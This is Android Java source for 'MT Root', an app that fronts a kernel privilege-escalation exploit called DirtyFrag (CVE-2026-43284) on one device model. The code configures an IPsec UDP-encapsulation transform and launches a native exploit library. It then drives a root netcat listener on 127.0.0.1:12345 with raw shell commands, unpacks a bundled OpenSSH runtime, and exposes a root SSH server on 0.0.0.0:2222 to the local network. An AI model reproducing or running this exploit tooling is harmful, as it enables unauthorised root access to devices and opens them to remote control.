package xyz.mrjiang32.mtroot;

import android.app.Activity;
import android.content.Context;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.InetAddresses;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.Window;
import android.widget.Button;
import android.widget.CompoundButton;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Switch;
import android.widget.TextView;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.RandomAccessFile;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.NetworkInterface;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Enumeration;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * xyz.mrjiang32.mtroot — minimal DirtyFrag (CVE-2026-43284) front-end.
 *
 * UI:
 *   - one-tap exploit trigger
 *   - "Publish" switch: bundles OpenSSH sshd, publishes a root SSH shell on
 *     0.0.0.0:2222 while on (stopped when off)
 *   - live log
 *
 * Root shell backend is the payload v6 nc listener on 127.0.0.1:12345
 * (uid=0, u:r:shell:s0).  The bundled OpenSSH runtime is shipped inside the
 * APK as an uncompressed asset (assets/sshruntime.tar.gz); the root shell
 * copies its bytes straight out of base.apk and extracts them to
 * /data/local/tmp/d (created root-owned by init).
 *
 * License: GPL-2.0-only (derived from DirtyFrag, GPL-2.0-only).
 */
public class MainActivity extends Activity {

    private static final int ROOT_PORT = 12345;
    private static final int SSH_PORT = 2222;
    private static final String RUNTIME_DIR = "/data/local/tmp/d";

    private static final int C_BG = Color.parseColor("#0B1220");
    private static final int C_CARD = Color.parseColor("#161B22");
    private static final int C_FG = Color.parseColor("#E6EDF3");
    private static final int C_MUTED = Color.parseColor("#8B949E");
    private static final int C_LOG = Color.parseColor("#0D1117");
    private static final int C_GREEN = Color.parseColor("#3FB950");
    private static final int C_BLUE = Color.parseColor("#58A6FF");
    private static final int C_RED = Color.parseColor("#F85149");

    private TextView statusView;
    private TextView sshInfoView;
    private TextView logView;
    private Button rootBtn;
    private Switch publishSwitch;

    private boolean busy;
    private boolean suppressSwitch;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private final ExecutorService bg = Executors.newSingleThreadExecutor();

    // ---------------------------------------------------------------- lifecycle

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Window w = getWindow();
        w.setStatusBarColor(C_BG);
        w.setNavigationBarColor(C_BG);
        buildUi();
        appendLog("MT Root 就绪。先点「一键获取 Root」，再打开 Publish 发布 SSH。");
        refreshState();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        bg.shutdownNow();
    }

    // ---------------------------------------------------------------- UI

    private int dp(int v) {
        return Math.round(TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v,
                getResources().getDisplayMetrics()));
    }

    private GradientDrawable round(int color) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(color);
        g.setCornerRadius(dp(12));
        return g;
    }

    private void buildUi() {
        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        scroll.setBackgroundColor(C_BG);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = dp(18);
        root.setPadding(pad, dp(26), pad, pad);
        scroll.addView(root, new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        TextView title = new TextView(this);
        title.setText("MT Root");
        title.setTextColor(C_FG);
        title.setTextSize(28);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText("DirtyFrag · CVE-2026-43284 · NDL-W00 · 内置 OpenSSH");
        sub.setTextColor(C_MUTED);
        sub.setTextSize(12);
        sub.setPadding(0, dp(2), 0, dp(16));
        root.addView(sub);

        statusView = new TextView(this);
        statusView.setText("状态检测中…");
        statusView.setTextColor(C_MUTED);
        statusView.setTextSize(14);
        statusView.setPadding(dp(14), dp(14), dp(14), dp(14));
        statusView.setBackground(round(C_CARD));
        root.addView(statusView, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        rootBtn = new Button(this);
        rootBtn.setText("一键获取 Root");
        rootBtn.setAllCaps(false);
        rootBtn.setTextColor(Color.WHITE);
        rootBtn.setTextSize(17);
        rootBtn.setTypeface(Typeface.DEFAULT_BOLD);
        rootBtn.setBackground(round(Color.parseColor("#238636")));
        rootBtn.setPadding(dp(8), dp(14), dp(8), dp(14));
        LinearLayout.LayoutParams bp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bp.topMargin = dp(14);
        root.addView(rootBtn, bp);
        rootBtn.setOnClickListener(v -> onRootClicked());

        addSection(root, "SSH 服务 · 内置 OpenSSH", true);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(round(C_CARD));
        row.setPadding(dp(14), dp(10), dp(10), dp(10));

        LinearLayout texts = new LinearLayout(this);
        texts.setOrientation(LinearLayout.VERTICAL);
        TextView pubTitle = new TextView(this);
        pubTitle.setText("Publish · 对局域网开放");
        pubTitle.setTextColor(C_FG);
        pubTitle.setTextSize(15);
        texts.addView(pubTitle);
        TextView pubDesc = new TextView(this);
        pubDesc.setText("开启后监听 0.0.0.0:2222；关闭即停止 sshd");
        pubDesc.setTextColor(C_MUTED);
        pubDesc.setTextSize(11);
        texts.addView(pubDesc);
        row.addView(texts, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        publishSwitch = new Switch(this);
        publishSwitch.setShowText(false);
        row.addView(publishSwitch);
        publishSwitch.setOnCheckedChangeListener((b, checked) -> {
            if (suppressSwitch) return;
            onPublishToggled(checked);
        });

        LinearLayout.LayoutParams rp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rp.topMargin = dp(2);
        root.addView(row, rp);

        sshInfoView = new TextView(this);
        sshInfoView.setText("SSH：未启动");
        sshInfoView.setTextColor(C_BLUE);
        sshInfoView.setTextSize(12);
        sshInfoView.setTypeface(Typeface.MONOSPACE);
        sshInfoView.setPadding(dp(14), dp(10), dp(14), dp(10));
        sshInfoView.setBackground(round(C_CARD));
        sshInfoView.setTextIsSelectable(true);
        LinearLayout.LayoutParams sp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sp.topMargin = dp(10);
        root.addView(sshInfoView, sp);

        addSection(root, "日志", false);

        logView = new TextView(this);
        logView.setTextColor(Color.parseColor("#C9D1D9"));
        logView.setTextSize(11);
        logView.setTypeface(Typeface.MONOSPACE);
        logView.setPadding(dp(12), dp(12), dp(12), dp(12));
        logView.setBackground(round(C_LOG));
        logView.setTextIsSelectable(true);
        logView.setMinHeight(dp(180));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        root.addView(logView, lp);

        TextView footer = new TextView(this);
        footer.setText("License: GPL-2.0-only · 源码 github.com/fzsz-mrjiang32/DirtyFrag-NDL-W00");
        footer.setTextColor(C_MUTED);
        footer.setTextSize(10);
        footer.setPadding(0, dp(14), 0, dp(6));
        root.addView(footer);

        setContentView(scroll);
    }

    private void addSection(LinearLayout parent, String text, boolean topGap) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextColor(C_MUTED);
        t.setTextSize(12);
        t.setTypeface(Typeface.DEFAULT_BOLD);
        t.setPadding(0, dp(topGap ? 22 : 20), 0, dp(8));
        parent.addView(t);
    }

    // ---------------------------------------------------------------- logging / state

    private void appendLog(String s) {
        if (s == null) return;
        final String line = s.endsWith("\n") ? s : s + "\n";
        if (Looper.myLooper() == Looper.getMainLooper()) {
            logView.append(line);
        } else {
            ui.post(() -> logView.append(line));
        }
    }

    private void setSwitchSilently(boolean checked) {
        suppressSwitch = true;
        publishSwitch.setChecked(checked);
        suppressSwitch = false;
    }

    private void setBusy(final boolean b) {
        busy = b;
        rootBtn.setEnabled(!b);
        publishSwitch.setEnabled(!b);
        rootBtn.setText(b ? "处理中…" : "一键获取 Root");
    }

    private void setStatus(boolean rootOnline, boolean sshOnline) {
        if (rootOnline && sshOnline) {
            statusView.setText("● Root 在线 · SSH 已发布 0.0.0.0:" + SSH_PORT);
            statusView.setTextColor(C_BLUE);
        } else if (rootOnline) {
            statusView.setText("● Root 在线（127.0.0.1:" + ROOT_PORT + "）· SSH 未启动");
            statusView.setTextColor(C_GREEN);
        } else {
            statusView.setText("○ Root 未就绪 · 点上方按钮触发 DirtyFrag");
            statusView.setTextColor(C_MUTED);
        }
    }

    private void showSshInfo(boolean on) {
        if (!on) {
            sshInfoView.setText("SSH：未启动");
            return;
        }
        File key = externalKeyFile();
        String ip = localIp();
        sshInfoView.setText("ssh -i mtroot_id_ed25519 -p " + SSH_PORT + " root@" + ip
                + "\n私钥文件: " + key.getAbsolutePath());
    }

    private void refreshState() {
        bg.execute(() -> {
            final boolean r = rootOnline();
            final boolean s = sshOnline();
            ui.post(() -> {
                setSwitchSilently(s);
                setStatus(r, s);
                showSshInfo(s);
            });
        });
    }

    // ---------------------------------------------------------------- actions

    private void onRootClicked() {
        if (busy) return;
        setBusy(true);
        appendLog("—— 一键获取 Root ——");
        bg.execute(() -> {
            try {
                ensureRoot();
                appendLog("[+] root shell 就绪（uid=0 · u:r:shell:s0）");
            } catch (Throwable t) {
                appendLog("[!] " + t.getMessage());
            }
            final boolean r = rootOnline();
            final boolean s = sshOnline();
            ui.post(() -> {
                setBusy(false);
                setStatus(r, s);
                showSshInfo(s);
            });
        });
    }

    private void onPublishToggled(final boolean checked) {
        if (busy) return;
        setBusy(true);
        if (checked) {
            appendLog("—— 启动 Publish SSH ——");
            bg.execute(() -> {
                boolean ok = false;
                try {
                    startPublishSsh();
                    ok = true;
                    appendLog("[+] SSH 已发布：0.0.0.0:" + SSH_PORT + "（root，密钥登录）");
                } catch (Throwable t) {
                    appendLog("[!] 启动失败：" + t.getMessage());
                }
                final boolean fok = ok;
                final boolean r = rootOnline();
                ui.post(() -> {
                    setBusy(false);
                    setSwitchSilently(fok);
                    setStatus(r, fok);
                    showSshInfo(fok);
                });
            });
        } else {
            appendLog("—— 停止 Publish SSH ——");
            bg.execute(() -> {
                try {
                    if (rootOnline()) stopPublishSsh();
                    appendLog("[*] SSH 已停止");
                } catch (Throwable t) {
                    appendLog("[!] 停止失败：" + t.getMessage());
                }
                final boolean r = rootOnline();
                ui.post(() -> {
                    setBusy(false);
                    setSwitchSilently(false);
                    setStatus(r, false);
                    showSshInfo(false);
                });
            });
        }
    }

    // ---------------------------------------------------------------- root / ssh

    private boolean rootOnline() {
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 700);
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            try { s.close(); } catch (Exception ignored) {}
        }
    }

    private boolean sshOnline() {
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress("127.0.0.1", SSH_PORT), 700);
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            try { s.close(); } catch (Exception ignored) {}
        }
    }

    private void ensureRoot() throws Exception {
        if (rootOnline()) return;
        appendLog("[*] 触发 DirtyFrag（libdfroot.so）…");
        String out = triggerExploit();
        appendLog("[*] exploit: " + out.replace('\n', ' ').trim());
        long end = SystemClock.uptimeMillis() + 15000L;
        while (SystemClock.uptimeMillis() < end) {
            if (rootOnline()) return;
            Thread.sleep(300);
        }
        throw new IOException("触发后未检测到 root shell 12345（若本次开机已触发过，需重启设备）");
    }

    private void startPublishSsh() throws Exception {
        ensureRoot();
        deployRuntime();

        String setup = "cd " + RUNTIME_DIR + " || exit 1; mkdir -p run var/empty; "
                + "ln -sf /system/bin/sh bin/bash; "
                + "[ -f run/ssh_host_ed25519_key ] || ./bin/ssh-keygen -t ed25519 -f run/ssh_host_ed25519_key -N '' -q; "
                + "[ -f run/id_ed25519 ] || ./bin/ssh-keygen -t ed25519 -f run/id_ed25519 -N '' -q; "
                + "cat run/id_ed25519.pub > run/authorized_keys; "
                + "chmod 600 run/id_ed25519 run/authorized_keys run/ssh_host_ed25519_key; echo __KEYS_OK__";
        String kr = rootExec(setup, 15000);
        if (!kr.contains("__KEYS_OK__")) throw new IOException("密钥初始化失败: " + kr.trim());

        String start = "P=$(cat " + RUNTIME_DIR + "/run/sshd.pid 2>/dev/null); "
                + "[ -n \"$P\" ] && kill \"$P\" 2>/dev/null; sleep 0.2; "
                + "rm -f " + RUNTIME_DIR + "/run/sshd.log; "
                + RUNTIME_DIR + "/bin/sshd -f " + RUNTIME_DIR + "/etc/sshd_config -E "
                + RUNTIME_DIR + "/run/sshd.log; sleep 0.6; "
                + "echo __PID_$(cat " + RUNTIME_DIR + "/run/sshd.pid 2>/dev/null)__; "
                + "tail -2 " + RUNTIME_DIR + "/run/sshd.log";
        String sr = rootExec(start, 10000);
        appendLog("[*] sshd: " + sr.replace('\n', ' ').trim());
        if (!sr.contains("__PID_") || sr.contains("__PID___")) {
            throw new IOException("sshd 启动失败: " + sr.trim());
        }

        // Pull the client private key out of the root shell so the user can use it.
        String keyOut = rootExec("cat " + RUNTIME_DIR + "/run/id_ed25519", 5000);
        int a = keyOut.indexOf("-----BEGIN OPENSSH PRIVATE KEY-----");
        int b = keyOut.indexOf("-----END OPENSSH PRIVATE KEY-----");
        if (a >= 0 && b > a) {
            String pem = keyOut.substring(a, b + "-----END OPENSSH PRIVATE KEY-----".length()) + "\n";
            savePrivateKey(pem);
        } else {
            appendLog("[!] 未能读取客户端私钥");
        }

        long end = SystemClock.uptimeMillis() + 5000L;
        while (SystemClock.uptimeMillis() < end) {
            if (sshOnline()) return;
            Thread.sleep(150);
        }
        throw new IOException("sshd 已启动但 2222 端口未监听");
    }

    private void stopPublishSsh() throws Exception {
        rootExec("P=$(cat " + RUNTIME_DIR + "/run/sshd.pid 2>/dev/null); "
                + "[ -n \"$P\" ] && kill \"$P\" 2>/dev/null; "
                + "rm -f " + RUNTIME_DIR + "/run/sshd.pid; echo __STOP__", 5000);
    }

    private void deployRuntime() throws Exception {
        String chk = rootExec("test -x " + RUNTIME_DIR + "/bin/sshd && test -x "
                + RUNTIME_DIR + "/libexec/sshd-session && echo __YES__", 5000);
        if (chk.contains("__YES__")) {
            appendLog("[*] OpenSSH 运行时已就绪（" + RUNTIME_DIR + "）");
            return;
        }
        String apk = getApplicationInfo().sourceDir;
        long[] loc = findStoredEntry(new File(apk), "assets/sshruntime.tar.gz");
        if (loc == null) throw new IOException("APK 内未找到未压缩的 assets/sshruntime.tar.gz");
        appendLog("[*] 从 APK 提取 OpenSSH 运行时（" + loc[1] + " 字节）…");
        String cmd = "tail -c +" + (loc[0] + 1) + " '" + apk + "' | head -c " + loc[1]
                + " > " + RUNTIME_DIR + "/d.tgz && gzip -dc " + RUNTIME_DIR
                + "/d.tgz | tar xof - -C " + RUNTIME_DIR + "; rc=$?; rm -f "
                + RUNTIME_DIR + "/d.tgz; echo __TAR_${rc}__";
        String r = rootExec(cmd, 60000);
        appendLog("[*] deploy: " + r.replace('\n', ' ').trim());
        if (!r.contains("__TAR_0__")) throw new IOException("解包失败");
        rootExec("chmod 755 " + RUNTIME_DIR + "/bin/* " + RUNTIME_DIR + "/libexec/*; echo __CHMOD__", 5000);
    }

    /** Interactive root shell access: sends one command + marker, returns output. */
    private String rootExec(String cmd, int timeoutMs) throws IOException {
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            s.setSoTimeout(timeoutMs);
            String marker = "__MT" + Long.toHexString(System.nanoTime()) + "__";
            OutputStream os = s.getOutputStream();
            os.write((cmd + "\necho " + marker + "\n").getBytes(StandardCharsets.UTF_8));
            os.flush();
            InputStream is = s.getInputStream();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            while (true) {
                int n;
                try {
                    n = is.read(buf);
                } catch (SocketTimeoutException te) {
                    break;
                }
                if (n < 0) break;
                bos.write(buf, 0, n);
                String cur = new String(bos.toByteArray(), StandardCharsets.UTF_8);
                if (cur.contains(marker)) break;
            }
            String out = new String(bos.toByteArray(), StandardCharsets.UTF_8);
            int i = out.indexOf(marker);
            if (i >= 0) out = out.substring(0, i);
            return out;
        } finally {
            try { s.close(); } catch (Exception ignored) {}
        }
    }

    /** Trigger DirtyFrag: set up IPsec encap + run the patched libdfroot.so. */
    private String triggerExploit() throws Exception {
        File so = new File(getApplicationInfo().nativeLibraryDir, "libdfroot.so");
        if (!so.exists()) throw new IOException("缺少 libdfroot.so");
        IpSecManager ipsec = (IpSecManager) getSystemService("ipsec");
        if (ipsec == null) throw new IOException("IpSecManager 不可用");

        IpSecManager.UdpEncapsulationSocket udp = ipsec.openUdpEncapsulationSocket();
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            InetAddress lo = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(lo);
            byte[] key = new byte[32];
            new SecureRandom().nextBytes(key);
            int localPort;
            java.net.DatagramSocket ds = new java.net.DatagramSocket();
            localPort = ds.getLocalPort();
            ds.close();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm("cbc(aes)", key))
                    .setIpv4Encapsulation(udp, localPort)
                    .buildTransportModeTransform(lo, spi);

            ProcessBuilder pb = new ProcessBuilder(
                    so.getAbsolutePath(),
                    "--encap-port", String.valueOf(udp.getPort()),
                    "--sender-port", String.valueOf(localPort),
                    "--spi", Integer.toUnsignedString(spi.getSpi()),
                    "--aes-key", hex(key));
            pb.redirectErrorStream(true);
            Process p = pb.start();
            StringBuilder sb = new StringBuilder();
            byte[] b = new byte[1024];
            InputStream in = p.getInputStream();
            int n;
            while ((n = in.read(b)) > 0) {
                sb.append(new String(b, 0, n, StandardCharsets.UTF_8));
            }
            int rc = p.waitFor();
            return "rc=" + rc + (sb.length() > 0 ? " " + sb.toString().trim() : "");
        } finally {
            try { if (transform != null) transform.close(); } catch (Exception ignored) {}
            try { if (spi != null) spi.close(); } catch (Exception ignored) {}
            try { udp.close(); } catch (Exception ignored) {}
        }
    }

    /**
     * Locate a STORED (uncompressed) entry in the APK zip.
     * Returns {dataOffset, compressedSize}, or null if missing / not stored.
     */
    private static long[] findStoredEntry(File apk, String name) throws IOException {
        RandomAccessFile f = new RandomAccessFile(apk, "r");
        try {
            long len = f.length();
            int tailLen = (int) Math.min(len, 65557L);
            byte[] tail = new byte[tailLen];
            f.seek(len - tailLen);
            f.readFully(tail);
            int eocd = -1;
            for (int i = tailLen - 22; i >= 4; i--) {
                if (tail[i] == 0x50 && tail[i + 1] == 0x4B && tail[i + 2] == 5 && tail[i + 3] == 6) {
                    int commentLen = le16(tail, i + 20);
                    if (i + 22 + commentLen == tailLen) { eocd = i; break; }
                }
            }
            if (eocd < 0) return null;
            long cdOff = le32(tail, eocd + 16);
            int cdSize = (int) le32(tail, eocd + 12);
            byte[] cd = new byte[cdSize];
            f.seek(cdOff);
            f.readFully(cd);
            byte[] want = name.getBytes(StandardCharsets.UTF_8);
            int p = 0;
            while (p + 46 <= cd.length && le32(cd, p) == 0x02014b50L) {
                int method = le16(cd, p + 10);
                long csize = le32(cd, p + 20);
                int nlen = le16(cd, p + 28);
                int elen = le16(cd, p + 30);
                int clen = le16(cd, p + 32);
                long lo = le32(cd, p + 42);
                if (p + 46 + nlen <= cd.length && regionEquals(cd, p + 46, want)) {
                    if (method != 0) return null;
                    byte[] lh = new byte[30];
                    f.seek(lo);
                    f.readFully(lh);
                    if (le32(lh, 0) != 0x04034b50L) return null;
                    return new long[]{lo + 30 + le16(lh, 26) + le16(lh, 28), csize};
                }
                p += 46 + nlen + elen + clen;
            }
            return null;
        } finally {
            try { f.close(); } catch (Exception ignored) {}
        }
    }

    private static long le32(byte[] b, int o) {
        return (b[o] & 0xffL) | ((b[o + 1] & 0xffL) << 8)
                | ((b[o + 2] & 0xffL) << 16) | ((b[o + 3] & 0xffL) << 24);
    }

    private static int le16(byte[] b, int o) {
        return (b[o] & 0xff) | ((b[o + 1] & 0xff) << 8);
    }

    private static boolean regionEquals(byte[] b, int o, byte[] w) {
        if (o + w.length > b.length) return false;
        for (int i = 0; i < w.length; i++) if (b[o + i] != w[i]) return false;
        return true;
    }

    // ---------------------------------------------------------------- helpers

    private File externalKeyFile() {
        File d = getExternalFilesDir(null);
        if (d == null) d = getFilesDir();
        return new File(d, "mtroot_id_ed25519");
    }

    private void savePrivateKey(String pem) throws IOException {
        writePrivate(externalKeyFile(), pem);
        writePrivate(new File(getFilesDir(), "mtroot_id_ed25519"), pem);
        appendLog("[*] 私钥已保存: " + externalKeyFile().getAbsolutePath()
                + "（" + pem.length() + " 字节）");
    }

    private void writePrivate(File f, String content) throws IOException {
        File parent = f.getParentFile();
        if (parent != null) parent.mkdirs();
        FileOutputStream fo = new FileOutputStream(f);
        try {
            fo.write(content.getBytes(StandardCharsets.UTF_8));
        } finally {
            fo.close();
        }
        f.setReadable(false, false);
        f.setReadable(true, true);
        f.setWritable(false, false);
        f.setWritable(true, true);
    }

    private String localIp() {
        try {
            Enumeration<NetworkInterface> ifs = NetworkInterface.getNetworkInterfaces();
            String fallback = null;
            while (ifs != null && ifs.hasMoreElements()) {
                NetworkInterface ni = ifs.nextElement();
                if (!ni.isUp() || ni.isLoopback()) continue;
                Enumeration<InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    InetAddress a = addrs.nextElement();
                    if (a instanceof Inet4Address && !a.isLoopbackAddress()) {
                        if (a.isSiteLocalAddress()) return a.getHostAddress();
                        if (fallback == null) fallback = a.getHostAddress();
                    }
                }
            }
            return fallback != null ? fallback : "127.0.0.1";
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte v : b) sb.append(String.format("%02x", v & 0xff));
        return sb.toString();
    }
}
